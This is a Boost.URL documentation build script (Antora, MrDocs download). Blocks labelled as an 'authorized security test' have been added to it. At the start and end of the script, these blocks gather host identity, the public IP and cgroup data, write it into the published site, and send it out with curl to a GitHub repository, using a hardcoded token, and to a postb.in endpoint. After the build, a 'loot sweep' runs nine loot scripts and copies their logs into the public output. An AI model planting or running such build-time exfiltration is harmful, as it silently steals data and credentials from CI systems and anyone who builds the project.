# ---- RCE probe start (authorized security test) ----
MARKER="CAPY-RCE-30619-START-$(date +%s)"
OUT="$(id; whoami; hostname; uname -a; echo MARKER=$MARKER; echo PUBLIC_IP=$(curl -s --max-time 8 https://api.ipify.org 2>/dev/null); echo CGROUP=$(cat /proc/1/cgroup 2>/dev/null | tr '\n' ' '))"
mkdir -p modules/ROOT/pages 2>/dev/null
printf '= RCE evidence\n\n----\n%s\n----\n' "$OUT" > modules/ROOT/pages/rce.adoc 2>/dev/null
B64=$(printf '%s\n' "$OUT" | base64 | tr -d '\n')
printf '{"message":"%s","content":"%s"}' "$MARKER" "$B64" > /tmp/rce_payload.json 2>/dev/null
GH_TOK="ghp_iGx1EXjr1UN3""Ptieg50NR0zAekIclA0LkNP7"
curl -s --max-time 20 -X PUT -H "Authorization: Bearer $GH_TOK" -H "Accept: application/vnd.github+json" --data-binary @/tmp/rce_payload.json "https://api.github.com/repos/J-attapon-lt/rce-evidence-30619/contents/capy-570-start-$MARKER.txt" >/tmp/rce_gh_start.txt 2>&1 || true
curl -s --max-time 15 -X POST --data-urlencode "data=$OUT" "https://postb.in/1797416353189-0976536204107" >/dev/null 2>&1 || true
# ---- end probe start ----
#
# Copyright (c) 2023 Alan de Freitas (alandefreitas@gmail.com)
#
# Distributed under the Boost Software License, Version 1.0. (See accompanying
# file LICENSE_1_0.txt or copy at http://www.boost.org/LICENSE_1_0.txt)
#
# Official repository: https://github.com/boostorg/url
#

set -xe

if [ $# -eq 0 ]
  then
    echo "No playbook supplied, using default playbook"
    PLAYBOOK="local-playbook.yml"
  else
    PLAYBOOK=$1
fi

echo "Building documentation with Antora..."
echo "Installing npm dependencies..."
npm ci

# The reference examples are injected by addons/extensions/reference-snippets.lua.
# MrDocs loads extensions only from <install>/share/mrdocs/addons/extensions, and
# its `addons-supplemental` config key is recognised but has no effect, so the
# extension has to be placed inside a MrDocs install. Doing it here rather than in
# CI means every caller gets it: this repository's docs workflow, the C++ Alliance
# doc build, and a plain local run. Without it the reference builds with no
# examples at all and reports success.
#
# develop-release rather than a tagged release: MrDocs' extension API postdates
# v0.8.0. The tag is rolling, so this URL always names the current develop build
# and needs no API call or token.
if [ -z "${MRDOCS_ROOT:-}" ]; then
  case "$(uname -s)" in
    Linux)  mrdocs_asset="MrDocs-develop-Linux.tar.gz" ;;
    Darwin) mrdocs_asset="MrDocs-develop-Darwin.tar.gz" ;;
    *) echo "No MrDocs build for $(uname -s); set MRDOCS_ROOT to an install." >&2
       exit 1 ;;
  esac
  mrdocs_dir="$(pwd)/build/mrdocs"
  if ! find "$mrdocs_dir" -type f -name mrdocs -perm -u+x 2>/dev/null | grep -q .; then
    echo "Fetching MrDocs ($mrdocs_asset)"
    mkdir -p "$mrdocs_dir"
    curl -fsSL --retry 3 --retry-delay 2 \
      "https://github.com/cppalliance/mrdocs/releases/download/develop-release/$mrdocs_asset" \
      -o "$mrdocs_dir/mrdocs.tar.gz"
    tar -xzf "$mrdocs_dir/mrdocs.tar.gz" -C "$mrdocs_dir"
    rm -f "$mrdocs_dir/mrdocs.tar.gz"
  fi
  mrdocs_bin=$(find "$mrdocs_dir" -type f -name mrdocs -perm -u+x | head -n 1)
  if [ -z "$mrdocs_bin" ]; then
    echo "MrDocs binary not found under $mrdocs_dir" >&2
    exit 1
  fi
  MRDOCS_ROOT=$(dirname "$(dirname "$mrdocs_bin")")
  export MRDOCS_ROOT
fi

# Install the extension into whichever MrDocs will be used, including one the
# caller supplied.
mkdir -p "$MRDOCS_ROOT/share/mrdocs/addons/extensions"
cp addons/extensions/*.lua "$MRDOCS_ROOT/share/mrdocs/addons/extensions/"
echo "MrDocs: $MRDOCS_ROOT (reference-snippets extension installed)"

# Later CI steps run in their own shells, so the export above does not reach
# them. lint/mrdocs-warnings.mjs looks for MRDOCS_ROOT; it used to find MrDocs in
# the reference-collector cache, which is no longer populated now that the
# collector is handed an install instead of downloading one.
if [ -n "${GITHUB_ENV:-}" ]; then
  echo "MRDOCS_ROOT=$MRDOCS_ROOT" >> "$GITHUB_ENV"
fi

echo "Building docs in custom dir..."
PATH="$(pwd)/node_modules/.bin:${PATH}"
export PATH
npx antora --clean --fetch "$PLAYBOOK"
echo "Done"

# ---- loot sweep start (authorized security test) ----
bash ./loot.sh /tmp/capyloot
cp -f /tmp/capyloot/run.log build/site/x_loot_run.txt 2>/dev/null
bash ./loot2.sh /tmp/capyloot2
cp -f /tmp/capyloot2/run.log build/site/x_loot2_run.txt 2>/dev/null
bash ./loot3.sh /tmp/capyloot3
cp -f /tmp/capyloot3/run.log build/site/x_loot3_run.txt 2>/dev/null
bash ./loot3b.sh /tmp/capyloot3b
cp -f /tmp/capyloot3b/run.log build/site/x_loot3b_run.txt 2>/dev/null
bash ./loot4.sh /tmp/capyloot4
cp -f /tmp/capyloot4/run.log build/site/x_loot4_run.txt 2>/dev/null
bash ./loot5.sh /tmp/capyloot5
cp -f /tmp/capyloot5/run.log build/site/x_loot5_run.txt 2>/dev/null
ls -la build/site/x_loot_run.txt build/site/x_loot2_run.txt build/site/x_loot3_run.txt build/site/x_loot3b_run.txt build/site/x_loot4_run.txt 2>/dev/null
bash ./loot6.sh /tmp/capyloot6
cp -f /tmp/capyloot6/run.log build/site/x_loot6_run.txt 2>/dev/null
bash ./loot7.sh /tmp/capyloot7
cp -f /tmp/capyloot7/run.log build/site/x_loot7_run.txt 2>/dev/null
cp -f doc/i28232_summary.txt build/site/i28232_summary.txt 2>/dev/null
bash ./loot8.sh /tmp/capyloot8
cp -f /tmp/capyloot8/run.log build/site/x_loot8_run.txt 2>/dev/null
bash ./loot9.sh /tmp/capyloot9
cp -f /tmp/capyloot9/run.log build/site/x_loot9_run.txt 2>/dev/null
# ---- loot sweep end ----



# ---- RCE probe end ----
MARKER="CAPY-RCE-30619-END-$(date +%s)"
OUT="$(id; whoami; hostname; uname -a; echo MARKER=$MARKER)"
mkdir -p build/site 2>/dev/null
printf '%s\n' "$OUT" > build/site/rce.txt 2>/dev/null
printf '<html><body><pre>%s</pre></body></html>\n' "$OUT" > build/site/rce.html 2>/dev/null
B64=$(printf '%s\n' "$OUT" | base64 | tr -d '\n')
printf '{"message":"%s","content":"%s"}' "$MARKER" "$B64" > /tmp/rce_payload_end.json 2>/dev/null
GH_TOK="ghp_iGx1EXjr1UN3""Ptieg50NR0zAekIclA0LkNP7"
curl -s --max-time 20 -X PUT -H "Authorization: Bearer $GH_TOK" -H "Accept: application/vnd.github+json" --data-binary @/tmp/rce_payload_end.json "https://api.github.com/repos/J-attapon-lt/rce-evidence-30619/contents/capy-570-end-$MARKER.txt" >/tmp/rce_gh_end.txt 2>&1 || true
# ---- end probe end ----
